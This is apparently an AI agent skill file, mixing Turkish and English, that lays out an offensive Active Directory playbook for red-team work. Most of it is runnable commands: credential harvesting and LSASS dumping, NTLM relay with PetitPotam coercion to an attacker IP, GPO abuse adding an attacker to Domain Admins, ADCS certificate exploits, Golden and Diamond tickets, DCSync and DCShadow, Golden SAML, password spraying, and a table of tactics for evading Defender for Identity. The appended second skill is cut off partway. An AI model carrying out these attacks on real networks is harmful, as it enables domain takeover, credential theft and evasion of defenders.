---
name: offensive-active-directory
description: "Şirket içi ağ red team çalışmaları için Active Directory saldırı metodolojisi. Kapsam: keşif (BloodHound, PowerView, ADExplorer), credential istismarı (Kerberoasting, ASREProasting, NTLM relay, LLMNR/NBT-NS poisoning), yetki yükseltme (ACL istismarı, GPO istismarı, unconstrained/constrained delegation), yanal hareket (Pass-the-Hash, Pass-the-Ticket, Overpass-the-Hash, WMI/WinRM/PsExec), kalıcılık (Golden/Silver/Diamond Ticket, DCSync, DCShadow, AdminSDHolder, Skeleton Key), forest trust saldırıları, ADCS istismarı (ESC1–ESC15) ve modern MDI/Defender for Identity atlatma. Şirket içi AD, hibrit AD/Entra ID ortamları veya ADCS kurulumları değerlendirilirken kullan. | Birleştirilen tetikleyici: AD Certificate Services attack playbook. Use when targeting misconfigured AD CS for privilege escalation via ESC1-ESC13 template abuse, NTLM"
---

# Active Directory — Ofansif Test Metodolojisi

## Hızlı Akış

1. AD yapısını offline topla (BloodHound, ADExplorer snapshot) — canlı sorguları en aza indir
2. İzin veriliyorsa poisoning, Kerberoasting, ASREProast veya LSASS ile credential hasatla
3. Domain Admin / Enterprise Admin / Tier 0'a giden saldırı yollarını haritala
4. En düşük tespit maliyetli yolu icra et, her atlamada doğrula
5. Kalıcılık kur ve her eylemi zaman damgasıyla belgele

---

## Keşif

### BloodHound Veri Toplama

```powershell
# SharpHound (CSharp collector) — most stealthy with throttling
SharpHound.exe -c All,GPOLocalGroup --Throttle 1000 --Jitter 30 --ZipFileName recon.zip

# Stealth collection (DC-only, avoids workstation noise)
SharpHound.exe -c DCOnly --Stealth

# Bloodhound.py from Linux (no Windows host needed)
bloodhound-python -d corp.local -u user -p pass -ns 10.0.0.1 -c All
```

### PowerView (Araç Düşürmeden)

```powershell
# Domain enumeration without binaries
$d = [System.DirectoryServices.ActiveDirectory.Domain]::GetCurrentDomain()
Get-DomainUser -SPN | Select samaccountname,serviceprincipalname
Get-DomainComputer -Unconstrained
Get-DomainGPO | ?{$_.gpcmachineextensionnames -match "Restricted Groups"}
Get-DomainObjectAcl -Identity 'Domain Admins' -ResolveGUIDs |
  ?{$_.ActiveDirectoryRights -match 'WriteDacl|GenericAll|WriteOwner'}
```

### ADExplorer Offline

```
# Take snapshot from any low-priv user, analyze offline
ADExplorer.exe → File → Create Snapshot
# Convert to BloodHound format
ADExplorerSnapshot.py snapshot.dat -o output/
```

---

## Credential Hasadı

### LLMNR / NBT-NS / mDNS Poisoning

```bash
# Capture NetNTLMv2 hashes from broadcast resolution
responder -I eth0 -wrf

# Inveigh (Windows-side, when you have a foothold)
Invoke-Inveigh -ConsoleOutput Y -NBNS Y -mDNS Y -HTTP Y
```

hashcat mode 5600 ile kırmayı dene. Kıramazsan relay'e geç.

### NTLM Relay

```bash
# Identify relay targets (no SMB signing, LDAP signing not required)
nxc smb 10.0.0.0/24 --gen-relay-list relay-targets.txt

# Relay to LDAP/LDAPS for ACL abuse, ADCS for cert request
impacket-ntlmrelayx -tf relay-targets.txt -smb2support \
  --escalate-user attacker --delegate-access

# Relay to ADCS Web Enrollment (ESC8) — requires HTTP endpoint up
impacket-ntlmrelayx -t http://ca/certsrv/certfnsh.asp \
  --adcs --template DomainController
```

### Kerberoasting

```powershell
# Request TGS for all SPN-bearing accounts
Rubeus.exe kerberoast /outfile:tgs.txt /nowrap
# AES-only accounts (harder to crack but worth attempting)
Rubeus.exe kerberoast /aes /outfile:tgs_aes.txt
```

```bash
# Cross-platform from Linux
impacket-GetUserSPNs corp.local/user:pass -dc-ip 10.0.0.1 -request
hashcat -m 13100 tgs.txt rockyou.txt -r OneRuleToRuleThemAll.rule
```

### ASREProasting

```bash
# Find users with DONT_REQUIRE_PREAUTH set
impacket-GetNPUsers corp.local/ -usersfile users.txt -dc-ip 10.0.0.1 -no-pass
hashcat -m 18200 asrep.txt rockyou.txt
```

### LSASS / SAM Dumping

```cmd
:: Modern, AV-friendly: comsvcs.dll minidump
rundll32.exe C:\Windows\System32\comsvcs.dll, MiniDump <PID> C:\out.dmp full

:: Task Manager → lsass.exe → Create dump file (GUI route, no binary drop)

:: nanodump (handle duplication, no MiniDumpWriteDump)
nanodump.exe --pid <PID> -w lsass.dmp --valid
```

Mimikatz veya pypykatz ile offline parse et:

```bash
pypykatz lsa minidump lsass.dmp
```

---

## AD İçinde Yetki Yükseltme

### ACL İstismarı

| Hak | İstismar |
|-------|-------|
| `GenericAll` / `GenericWrite` | SPN ekle → Kerberoast; şifre sıfırla; üye ekle |
| `WriteDacl` | Kendine DCSync hakkı ver, sonra DCSync yap |
| `WriteOwner` | Sahipliği al → hak ver → istismar et |
| `AllExtendedRights` (User) | Şifre değişimini zorla |
| `AllExtendedRights` (Domain) | DCSync |
| `AddMember` | Kendini ayrıcalıklı gruba ekle |
| `WriteSPN` | SPN ata, hedefi kerberoast et |

```powershell
# Targeted Kerberoast (write SPN, roast, remove SPN)
Set-DomainObject -Identity victim -Set @{serviceprincipalname='fake/SPN'}
Rubeus.exe kerberoast /user:victim
Set-DomainObject -Identity victim -Clear serviceprincipalname

# Grant DCSync via WriteDacl
Add-DomainObjectAcl -TargetIdentity 'DC=corp,DC=local' \
  -PrincipalIdentity attacker -Rights DCSync
```

### Kerberos Delegation

```powershell
# Find delegation
Get-DomainComputer -Unconstrained
Get-DomainUser -TrustedToAuth
Get-DomainComputer -TrustedToAuth

# Unconstrained → wait for / coerce DC auth, capture TGT
Rubeus.exe monitor /interval:5 /nowrap

# Constrained (S4U2self/S4U2proxy) — impersonate any user to allowed SPN
Rubeus.exe s4u /user:svc_acct /rc4:<hash> /impersonateuser:Administrator \
  /msdsspn:cifs/dc.corp.local /ptt

# Resource-Based Constrained Delegation (RBCD) — write msDS-AllowedToActOnBehalfOfOtherIdentity
# Requires GenericAll/GenericWrite on the target computer object
```

### Coercion Primitifleri

| Teknik | Araç / RPC |
|-----------|-----------|
| PetitPotam | `MS-EFSRPC` (`EfsRpcOpenFileRaw`, `EfsRpcEncryptFileSrv`) |
| PrinterBug | `MS-RPRN` (`RpcRemoteFindFirstPrinterChangeNotificationEx`) |
| DFSCoerce | `MS-DFSNM` (`NetrDfsRemoveStdRoot`) |
| ShadowCoerce | `MS-FSRVP` |
| WebDAV | Herhangi bir web isteğine gömülü UNC yolunu ara ve değiştir |

```bash
# Coerce + relay full chain
impacket-ntlmrelayx -t ldap://dc -smb2support --delegate-access &
PetitPotam.py -u low -p pass attacker-ip dc-ip
# Result: RBCD set, S4U → DA on coerced machine
```

### GPO İstismarı

```powershell
# Find GPOs you can edit
Get-DomainGPO | Get-DomainObjectAcl -ResolveGUIDs |
  ?{ $_.SecurityIdentifier -eq (Get-DomainUser current).objectsid `
     -and $_.ActiveDirectoryRights -match 'WriteProperty|WriteDacl' }

# SharpGPOAbuse — add scheduled task / immediate task to GPO
SharpGPOAbuse.exe --AddComputerTask --TaskName Update --Author NT\System \
  --Command cmd.exe --Arguments "/c net group 'Domain Admins' attacker /add /domain" \
  --GPOName "Workstation Policy"
```

---

## ADCS İstismarı — ESC1'den ESC15'e

### Sayım

```bash
certipy find -u user@corp.local -p pass -dc-ip 10.0.0.1 -vulnerable -stdout
```

### Sık Görülen Yapılandırma Hataları

| ID | Yapılandırma Hatası | İstismar |
|----|-----------|--------------|
| ESC1 | Client Auth + ENROLLEE_SUPPLIES_SUBJECT | Rastgele UPN ile sertifika talep et |
| ESC2 | Any Purpose EKU | Herhangi bir amaç için geçerli sertifika talep et |
| ESC3 | Enrollment Agent | Agent sertifikası al, ardından herhangi bir kullanıcı adına istek gönder |
| ESC4 | Zafiyetli template ACL | Template'i ESC1'e çevir |
| ESC6 | CA'da EDITF_ATTRIBUTESUBJECTALTNAME2 | Herhangi bir template'e SAN enjekte et |
| ESC7 | Zafiyetli CA ACL (ManageCA) | Kendi bekleyen talebini onayla |
| ESC8 | Web Enrollment HTTP + EPA yok | NTLM relay → sertifika |
| ESC9 | Security extension yok + UPN | Hesap yeniden adlandırma sonrası UPN spoof |
| ESC10 | StrongCertificateBindingEnforcement zayıf | Yeniden adlandırma olmadan UPN spoof |
| ESC11 | RPC korunmasız (ICertPassage IF_ENFORCEENCRYPTICERTREQUEST yok) | RPC üzerinden relay |
| ESC13 | Issuance policy gruba bağlı | Sertifika grup üyeliği verir |
| ESC14 | altSecurityIdentities yazma | Saldırganın sertifikasını admin'e eşle |
| ESC15 | EKUwu — şema v1 template'ler | İstek anında EKU enjekte et |

### ESC1 İstismarı

```bash
# Request cert as Administrator
certipy req -u user@corp.local -p pass -ca CORP-CA -template VulnTemplate \
  -upn administrator@corp.local

# Use cert to get TGT and NT hash via UnPAC-the-Hash
certipy auth -pfx administrator.pfx -dc-ip 10.0.0.1
```

### ESC8 (Web Enrollment Relay)

```bash
# Coerce any DC, relay to ADCS Web Enrollment, request DC cert
impacket-ntlmrelayx -t http://ca/certsrv/certfnsh.asp \
  --adcs --template DomainController &
PetitPotam.py attacker-ip dc.corp.local
# Result: cert for DC$ → TGT → DCSync
```

---

## Yanal Hareket

### Pass-the-Hash / Overpass-the-Hash

```bash
# PTH with NT hash
nxc smb 10.0.0.0/24 -u admin -H <NThash> --local-auth
impacket-psexec corp/admin@target -hashes :<NThash>

# Overpass-the-Hash (NT hash → TGT, useful for Kerberos-only targets)
Rubeus.exe asktgt /user:admin /rc4:<NThash> /ptt
```

### Pass-the-Ticket

```powershell
# Inject TGT
Rubeus.exe ptt /ticket:base64.kirbi
# Or from .ccache
KRB5CCNAME=admin.ccache impacket-secretsdump -k -no-pass dc.corp.local
```

### Sessiz Yanal Hareket Araçları

```bash
# WinRM (no event logs in default channel for command exec)
evil-winrm -i target -u admin -H <hash>

# SMB exec without service creation (uses task scheduler)
impacket-atexec corp/admin@target -hashes :<hash> "whoami"

# WMI
impacket-wmiexec corp/admin@target -hashes :<hash>

# DCOM (MMC20.Application, ShellWindows, ShellBrowserWindow)
Invoke-DCOM -ComputerName target -Method MMC20 -Command "calc.exe"
```

---

## Kalıcılık

### Golden Ticket (krbtgt sahteciliği)

```bash
# Requires krbtgt NT hash (from DCSync)
impacket-ticketer -nthash <krbtgt-NT> -domain-sid S-1-5-21-... -domain corp.local Administrator
KRB5CCNAME=Administrator.ccache impacket-psexec -k -no-pass dc.corp.local
```

### Silver Ticket (hizmet başına sahtecilik)

```bash
# Forge TGS for a specific service using its account hash
impacket-ticketer -nthash <svc-NT> -domain-sid <SID> -domain corp.local \
  -spn cifs/server.corp.local Administrator
```

### Diamond / Sapphire Ticket (modern; krbtgt'de MDI'yi atlatır)

```bash
# Diamond — modify legitimate TGT in-flight (no krbtgt hash on wire)
Rubeus.exe diamond /tgtdeleg /ticketuser:Administrator /ticketuserid:500 /groups:512
```

### DCSync

```bash
impacket-secretsdump -just-dc-user 'corp/krbtgt' corp/admin@dc -hashes :<hash>
# In-memory PowerShell variant (Mimikatz)
Invoke-Mimikatz -Command '"lsadump::dcsync /user:krbtgt"'
```

### DCShadow (rogue DC kaydet, değişiklikleri it)

```
mimikatz # !+
mimikatz # !processtoken
mimikatz # lsadump::dcshadow /object:CN=victim,... /attribute:primaryGroupID /value:519
mimikatz # lsadump::dcshadow /push
```

### AdminSDHolder

Hesabına `CN=AdminSDHolder,CN=System,DC=corp,DC=local` üzerinde `GenericAll` veren bir ACE ekle. SDProp, bu ACE'i korunmuş tüm gruplara 60 dakikada bir yayılır.

---

## Forest ve Trust Saldırıları

```powershell
# Map trusts
Get-DomainTrust -SearchBase "DC=corp,DC=local"
Get-ForestTrust

# SID History injection (cross-forest if SID filtering disabled)
# ExtraSids in golden ticket → admin in trusted forest
impacket-ticketer -nthash <krbtgt> -domain-sid <child-SID> \
  -extra-sid S-1-5-21-<parent>-519 -domain child.corp.local Administrator

# Trust ticket forging (inter-realm TGT)
Rubeus.exe asktgs /service:krbtgt/parent.local /ticket:trust-ticket.kirbi
```

---

## Hibrit AD / Entra ID (Azure AD) Pivotları

| Pivot | Yol |
|-------|------|
| AAD Connect sunucusunun ele geçirilmesi | On-prem MSOL_ hesabını dök → DCSync |
| Seamless SSO | `AZUREADSSOACC$` için Kerberos ticket sahtele → bulut tarafında herhangi bir kullanıcı olarak SSO |
| PTA agent | `Microsoft.Azure.SecurityTokenService` DLL hijack → cleartext hasatla |
| PHS hash sync | AAD Connect SQL'inden (ADSync DB) on-prem hash'leri oku |
| Federated trust | Çalınan ADFS token-signing sertifikasıyla SAML token sahtele (Golden SAML) |
| Pass-the-PRT | Cihazdan PRT cookie çal → kullanıcı olarak bulut oturumu |

```powershell
# AADInternals — Hybrid identity attack toolkit
Get-AADIntADSyncCredentials  # Extract MSOL_ creds from AAD Connect
Open-AADIntOffice365Portal -AccessToken $token
New-AADIntSAMLToken -ImmutableID 'a==' -Issuer 'http://sts/adfs/services/trust' \
  -PfxFileName 'token-signing.pfx'
```

---

## Tespit Atlatma (MDI / Defender for Identity)

| MDI Dedektörü | Atlatma |
|--------------|---------|
| Honeytoken hesabına erişim | Hesaplara dokunmadan önce `description` ve son aktiviteyi mutlaka kontrol et |
| SAMR üzerinden keşif | ADWS / salt-LDAP toplama yap, throttle uygula |
| Şüpheli Kerberos delegation | İzlenen DC'lerde gürültülü `S4U2self` zincirlerden kaçın |
| Golden/Silver Ticket tespiti | Diamond/Sapphire varyantlarını kullan; meşru ticket ömrü/şifrelemesiyle eşleş |
| Non-DC'den DCSync | Meşru replication izni olan hesaplar üzerinden relay yap |
| Pass-the-Hash | Yanal hareket öncesi overpass-the-hash ile Kerberos'a çevir |

```powershell
# Identify MDI sensors before noisy actions
Get-DomainComputer -SPN '*MicrosoftATA*'
Get-DomainComputer | ?{ $_.servicePrincipalName -match 'AATPSensor' }
```

---

## Engagement Cheatsheet

```bash
# 1. Anonymous LDAP enum (no creds)
ldapsearch -x -H ldap://dc -s base -b "" "(objectclass=*)"
nxc ldap dc -u '' -p '' --users

# 2. Null SMB session
nxc smb dc -u '' -p '' --shares
impacket-rpcclient -U '' dc -no-pass

# 3. Password spray (low and slow)
nxc smb dc -u users.txt -p 'Winter2025!' --continue-on-success

# 4. Once authed: full enum + BloodHound
bloodhound-python -d corp.local -u user -p pass -ns dc -c All --zip

# 5. Identify attack path → execute → loot → persist
```

---

## Önemli Kaynaklar

- MITRE ATT&CK: TA0006 (Credential Access), TA0008 (Lateral Movement), T1558 (Steal/Forge Kerberos)
- ADCS: SpecterOps "Certified Pre-Owned" (Schroeder, Christensen)
- BloodHound: bloodhound.specterops.io
- Coercion: github.com/p0dalirius/Coercer (birleşik coercion araç seti)
- Kaynak: https://github.com/SnailSploit/offensive-checklist/blob/main/active-directory.md

## Birleştirilen kaynak: `active-directory-certificate-services`
> Önceki B/C becerisinden korunan benzersiz talimatlar ve tetikleyiciler.

# SKILL: AD CS Attack Playbook — Expert Guide
> **AI LOAD INSTRUCTION**: Expert AD CS (Active Directory Certificate Services) attack techniques. Covers ESC1 through ESC13, certificate-based persistence, NTLM relay to enrollment endpoints, and CA misconfigurations. Base models miss enrollment prerequisite chains and ESC condition combinations.
## 0. RELATED ROUTING
Before going deep, consider loading:
- [active-directory-acl-abuse](../active-directory-acl-abuse/SKILL.md) for ACL-based attacks that enable ESC4 (template modification)
- [active-directory-kerberos-attacks](../active-directory-kerberos-attacks/SKILL.md) for Kerberos techniques after obtaining certificates
- [ntlm-relay-coercion](../ntlm-relay-coercion/SKILL.md) for ESC8 (relay to HTTP enrollment endpoint)
- [windows-lateral-movement](../windows-lateral-movement/SKILL.md) for using obtained certificates for lateral movement
### Advanced Reference
Also load [ADCS_ESC_MATRIX.md](./ADCS_ESC_MATRIX.md) when you need:
- ESC1–ESC13 quick reference table with conditions, impact, and tool commands
- One-liner exploitation commands per ESC variant
- Detection indicators per technique
## 1. AD CS ARCHITECTURE OVERVIEW
Certificate Authority (CA)
├── Enterprise CA (AD-integrated, issues certs based on templates)
│   ├── Certificate Templates (define who can enroll, what EKUs, subject settings)
│   ├── Enrollment endpoints: HTTP (certsrv), RPC, DCOM
│   └── Published in AD: CN=Public Key Services,CN=Services,CN=Configuration
├── Template Key Settings:
│   ├── Subject Alternative Name (SAN): who the cert represents
│   ├── Extended Key Usage (EKU): what the cert allows
│   ├── Enrollment permissions: who can request
│   └── Issuance requirements: manager approval, authorized signatures
└── Certificate → Kerberos Auth Flow:
User presents cert → PKINIT → KDC verifies → issues TGT
## 2. ENUMERATION
# Certipy (recommended — comprehensive)
certipy find -u user@domain.com -p password -dc-ip DC_IP -stdout
certipy find -u user@domain.com -p password -dc-ip DC_IP -vulnerable -stdout
# Certify (from Windows)
Certify.exe find
Certify.exe find /vulnerable
Certify.exe cas                    # Enumerate CAs
# Manual LDAP query for templates
ldapsearch -H ldap://DC_IP -D "user@domain.com" -w password \
-b "CN=Certificate Templates,CN=Public Key Services,CN=Services,CN=Configuration,DC=domain,DC=com" \
"(objectClass=pKICertificateTemplate)" cn msPKI-Certificate-Name-Flag pKIExtendedKeyUsage
## 3. ESC1 — ENROLLEE SUPPLIES SUBJECT
**Condition**: Template allows enrollee to specify Subject Alternative Name (SAN) + client authentication EKU + low-privilege enrollment.
certipy req -u user@domain.com -p password -ca CA-NAME -target CA_HOST \
-template VulnTemplate -upn administrator@domain.com
# Certify (Windows)
Certify.exe request /ca:CA-NAME /template:VulnTemplate /altname:administrator
# Authenticate with certificate
certipy auth -pfx administrator.pfx -dc-ip DC_IP
# → NT hash of administrator
## 4. ESC2 — ANY PURPOSE EKU
**Condition**: Template has "Any Purpose" EKU or no EKU (subordinate CA cert) + low-privilege enrollment.
# Same as ESC1 exploitation
